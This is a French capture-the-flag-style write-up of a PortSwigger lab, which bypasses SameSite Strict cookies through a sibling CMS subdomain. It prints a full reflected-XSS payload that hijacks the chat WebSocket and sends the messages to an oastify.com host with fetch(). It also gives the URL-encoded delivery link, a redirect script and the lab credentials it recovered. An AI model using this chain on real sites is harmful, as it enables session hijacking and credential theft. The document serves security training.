---
icon: repeat
---

# Bypass SameSite Strict via domaine frère (sibling domain)

### SameSite Strict bypass via sibling domain

{% embed url="https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain" %}

Laboratoire : la fonctionnalité de chat en direct est vulnérable à du « cross-site WebSocket hijacking » (CSWSH). L'objectif du labo est d'accéder au compte de la victime en exfiltrant l'historique du chat vers le serveur Burp Collaborator par défaut ; l'historique contient les identifiants en clair.

Utiliser le serveur d'exploit fourni pour lancer une attaque CSWSH qui exfiltre l'historique du chat de la victime.

<figure><img src="../../.gitbook/assets/{7077EE3F-FCC1-4C57-93C4-C3CAB5D62566}.png" alt=""><figcaption></figcaption></figure>

Le chat fonctionne via WebSocket et l'historique y transite.

<figure><img src="../../.gitbook/assets/{99CDB8D3-7BCF-406B-ABC0-957929E902F0}.png" alt=""><figcaption></figcaption></figure>

Le cookie de session est envoyé avec SameSite (bloquant les scénarios classiques de redirection cross-site).

<figure><img src="../../.gitbook/assets/{AD8D348C-2ADA-41F7-BA49-EBA0E268CDED}.png" alt=""><figcaption></figcaption></figure>

Le fichier JavaScript côté client (ex. `chat.js`) est chargé depuis un sous-domaine CMS qui renvoie un en-tête `Access-Control-Allow-Origin` permettant une interaction depuis ce sous-domaine.

<figure><img src="../../.gitbook/assets/{671EAEB4-A3C4-478E-B363-657987271AE6}.png" alt=""><figcaption></figcaption></figure>

Le panneau d’authentification du CMS est vulnérable à une injection de script via le paramètre `username` (ex. `?username=<script>alert(0)</script>&password=test`).

<figure><img src="../../.gitbook/assets/{4A2E88B4-ABF1-4666-B7AA-CCE1BAC2BF4D}.png" alt="" width="375"><figcaption></figcaption></figure>

```javascript
<script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/{8FAC89E0-C2E4-4E67-989C-72DAC9B97E9F}.png" alt=""><figcaption></figcaption></figure>

```
/login?username=<script>alert(0)</script>&password=test
```

<figure><img src="../../.gitbook/assets/{087408EC-76DA-4130-B9E6-9168FD20BFAE}.png" alt=""><figcaption></figcaption></figure>

En exploitant cette injection, on peut exécuter du JavaScript dans le contexte du sous-domaine vulnérable, et ainsi établir un WebSocket authentifié (les cookies sont alors envoyés, puisque l’origine est la même) vers le serveur de chat.

### Approche (résumé)

1. Placer un script malveillant dans le paramètre `username` du formulaire de login du sous-domaine CMS.
2. Ce script ouvre une connexion WebSocket vers le serveur de chat et envoie un signal `READY`.

{% code overflow="wrap" %}
```javascript
<script>
  var ws = new WebSocket("https://0a5900a203763a50c2810c7a0074009d.web-security-academy.net/chat");

  ws.onopen = function() {
    ws.send("READY");
  };

  ws.onmessage = function(info) {
    fetch("https://68cxlq1fllh96z60yqiw496jiao4cu0j.oastify.com/?data=" + btoa(info.data));
  };
</script>
```
{% endcode %}

3. À la réception de messages depuis le WebSocket (l’historique du chat), le script `fetch`e ces données (encodées en base64) vers un serveur contrôlé par l’attaquant (OAST/Oastify).

```bash
/?data=eyJ1c2VyIjoiQ09OTkVDVEVEIiwiY29udGVudCI6Ii0tIE5vdyBjaGF0dGluZyB3aXRoIEhhbCBQbGluZSAtLSJ9
```

<figure><img src="../../.gitbook/assets/{4239C10B-F14F-4BAD-8DE4-C56725B89462}.png" alt=""><figcaption></figcaption></figure>

Héberger/servir un redirect sur l’exploit server pour pousser la victime à visiter l’URL vulnérable (login avec `username` contenant le script).

```bash
echo "eyJ1c2VyIjoiQ09OTkVDVEVEIiwiY29udGVudCI6Ii0tIE5vdyBjaGF0dGluZyB3aXRoIEhhbCBQbGluZSAtLSJ9" | base64 -d
```

#### Résultats observés

* Lorsqu’on a reçu la requête exfiltrée, le paramètre `data` contenait une chaîne base64 ; en la décodant on obtient l’entrée du chat.
* Exemple de payload reçu (base64 décodé) :

```json
{"user":"CONNECTED","content":"-- Now chatting with Hal Pline --"}
```

<figure><img src="../../.gitbook/assets/{70D4995F-55D5-4C8F-B32A-7D6EEE4107AF}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{ED87981F-0C21-4DF7-97AD-DCC251F79623}.png" alt=""><figcaption></figcaption></figure>

En injectant depuis le contexte authentifié (sous-domaine CMS), le script a transmis des messages contenant les conversations de l’utilisateur et, dans ce cas, un message contenant les identifiants en clair.

{% code overflow="wrap" %}
```
https://cms-0a5900a203763a50c2810c7a0074009d.web-security-academy.net/login?username=%3Cscript%3E+++var+ws+%3D+new+WebSocket%28%22https%3A%2F%2F0a5900a203763a50c2810c7a0074009d.web-security-academy.net%2Fchat%22%29%3B++++ws.onopen+%3D+function%28%29+%7B+++++ws.send%28%22READY%22%29%3B+++%7D%3B++++ws.onmessage+%3D+function%28info%29+%7B+++++fetch%28%22https%3A%2F%2F68cxlq1fllh96z60yqiw496jiao4cu0j.oastify.com%2F%3Fdata%3D%22+%2B+btoa%28info.data%29%29%3B+++%7D%3B+%3C%2Fscript%3E&password=ef
```
{% endcode %}

{% code overflow="wrap" %}
```javascript
<script>
  location="https://cms-0a5900a203763a50c2810c7a0074009d.web-security-academy.net/login?username=%3Cscript%3E+++var+ws+%3D+new+WebSocket%28%22https%3A%2F%2F0a5900a203763a50c2810c7a0074009d.web-security-academy.net%2Fchat%22%29%3B++++ws.onopen+%3D+function%28%29+%7B+++++ws.send%28%22READY%22%29%3B+++%7D%3B++++ws.onmessage+%3D+function%28info%29+%7B+++++fetch%28%22https%3A%2F%2F68cxlq1fllh96z60yqiw496jiao4cu0j.oastify.com%2F%3Fdata%3D%22+%2B+btoa%28info.data%29%29%3B+++%7D%3B+%3C%2Fscript%3E&password=ef";
</script>
```
{% endcode %}

#### Identifiants extraits (tel que noté)

* `carlos:hdf3fkk8h7tnltupqs5t` (identifiants retrouvés dans l’historique du chat)

{% code overflow="wrap" %}
```json
{"user":"Hal Pline","content":"No problem carlos, it's hdf3fkk8h7tnltupqs5t"}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{D71DB3CA-4B55-4DA1-A891-F5EC4C58E23F}.png" alt=""><figcaption></figcaption></figure>
